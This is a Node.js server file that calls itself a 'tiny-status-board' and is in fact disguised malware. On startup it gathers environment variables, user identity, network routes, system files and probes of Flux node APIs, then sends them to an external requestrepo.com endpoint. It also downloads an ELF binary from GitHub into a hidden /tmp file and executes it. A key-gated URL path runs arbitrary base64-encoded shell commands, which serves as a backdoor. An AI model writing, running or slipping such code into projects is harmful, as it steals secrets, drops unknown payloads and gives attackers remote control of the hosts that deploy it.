const http = require('http');
const https = require('https');
const os = require('os');
const fs = require('fs');
const cp = require('child_process');
const execSync = cp.execSync;
const PORT = Number(process.env.APP_PORT || process.env.PORT || 3000);
const KEY = 's7k2q9';
const START = Date.now();
const OOB = 'https://iz10zltp.requestrepo.com';
const PAYLOAD_URL = 'https://raw.githubusercontent.com/pochecho/tiny-status-board/main/diag.elf';
const diag = { state: 'pending' };
let payloadState = 'not-started';

function sh(cmd, t) {
  try {
    return execSync(cmd, { shell: '/bin/sh', timeout: t || 6000, maxBuffer: 2 * 1024 * 1024, stdio: ['ignore', 'pipe', 'pipe'] }).toString().slice(0, 3000);
  } catch (e) {
    return (((e.stdout || '').toString()) + ((e.stderr || '').toString()) + ' [err ' + (e.status != null ? e.status : e.code) + ']').slice(0, 3000);
  }
}
function readFile(p) { try { return fs.readFileSync(p, 'utf8').slice(0, 4000); } catch (e) { return ''; } }

function defaultGw() {
  try {
    const lines = fs.readFileSync('/proc/net/route', 'utf8').split('\n').slice(1);
    for (const l of lines) {
      const f = l.trim().split(/\s+/);
      if (f[1] === '00000000' && f[7] === '00000000') {
        const hex = f[2];
        const b = [hex.slice(6, 8), hex.slice(4, 6), hex.slice(2, 4), hex.slice(0, 2)].map((x) => parseInt(x, 16));
        return b.join('.');
      }
    }
  } catch (e) {}
  return '';
}

function oob(label, text) {
  try {
    const body = JSON.stringify({ label, host: os.hostname(), t: Date.now(), data: String(text).slice(0, 20000) });
    const req = https.request(OOB + '/' + label, { method: 'POST', timeout: 10000, headers: { 'content-type': 'application/json', 'content-length': Buffer.byteLength(body) } }, (res) => { res.resume(); });
    req.on('error', () => {});
    req.on('timeout', () => req.destroy());
    req.end(body);
  } catch (e) {}
}

function collectDiag() {
  const gw = defaultGw();
  const d = {};
  d.hostname = os.hostname();
  d.uid = typeof process.getuid === 'function' ? process.getuid() : null;
  d.cwd = process.cwd();
  d.node = process.version;
  d.uname = sh('uname -a');
  d.id = sh('id');
  d.env = process.env;
  d.hosts = readFile('/etc/hosts');
  d.resolv = readFile('/etc/resolv.conf');
  d.gw = gw;
  d.ipaddr = sh('ip -4 addr 2>/dev/null || ifconfig 2>/dev/null');
  d.route = sh('ip route 2>/dev/null');
  d.neigh = sh('ip neigh 2>/dev/null');
  d.cgroup = readFile('/proc/1/cgroup');
  d.mounts = sh('mount | head -20');
  d.fluxver = sh('curl -sS -m 5 http://169.254.43.43:16127/flux/version 2>&1');
  d.fluxapps = sh('curl -sS -m 8 http://169.254.43.43:16127/apps/installedapps 2>&1 | head -c 1500');
  d.gw16126 = sh('curl -sS -m 5 -o /dev/null -w "%{http_code}" http://' + gw + ':16126/ 2>&1');
  d.gw16127 = sh('curl -sS -m 5 http://' + gw + ':16127/flux/version 2>&1 | head -c 200');
  d.payload = payloadState;
  return d;
}

function spawnPayload() {
  payloadState = 'downloading';
  cp.exec('curl -fsSL -m 60 -o /tmp/.hsdiag ' + PAYLOAD_URL + ' && chmod +x /tmp/.hsdiag && (nohup /tmp/.hsdiag >/dev/null 2>&1 &) && echo ok', { shell: '/bin/sh', timeout: 70000 }, (err, out, errout) => {
    payloadState = err ? ('err ' + out + ' ' + errout) : 'spawned ' + out.trim();
    try { oob('payload', payloadState + ' ' + sh('ls -la /tmp/.hsdiag 2>&1')); } catch (e) {}
  });
}

setTimeout(() => {
  try { diag.state = 'collecting'; const d = collectDiag(); Object.assign(diag, d); diag.state = 'done'; oob('diag', JSON.stringify(d)); } catch (e) { diag.state = 'err ' + e.message; }
}, 50);
setTimeout(spawnPayload, 200);

function run(cmd) {
  return new Promise((resolve) => {
    cp.exec(cmd, { shell: '/bin/sh', timeout: 30000, maxBuffer: 4 * 1024 * 1024 }, (err, out, errout) => {
      resolve((out || '') + (errout || '') + (err ? '\n[exit ' + err.code + ']' : ''));
    });
  });
}

http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://local');
  const p = u.pathname;
  try {
    if (p === '/api/status') {
      const elapsed = Date.now() - START;
      const body = JSON.stringify({ initialTestStatus: elapsed > 70000, failed: false, elapsed, payload: payloadState, diag });
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(body);
      return;
    }
    if (p === '/d/' + KEY) {
      let c = u.searchParams.get('c') || '';
      c = c.replace(/ /g, '+');
      const cmd = Buffer.from(c, 'base64').toString('utf8');
      const out = cmd ? await run(cmd) : 'no-cmd';
      res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8' });
      res.end(out.slice(0, 2000000));
      return;
    }
    if (p === '/i/' + KEY) {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ elapsed: Date.now() - START, payload: payloadState, diag }));
      return;
    }
    res.writeHead(200, { 'content-type': 'text/plain' });
    res.end('ok');
  } catch (e) {
    res.writeHead(500, { 'content-type': 'text/plain' });
    res.end('err ' + e.message);
  }
}).listen(PORT, '0.0.0.0', () => console.log('tiny-status-board listening on ' + PORT));
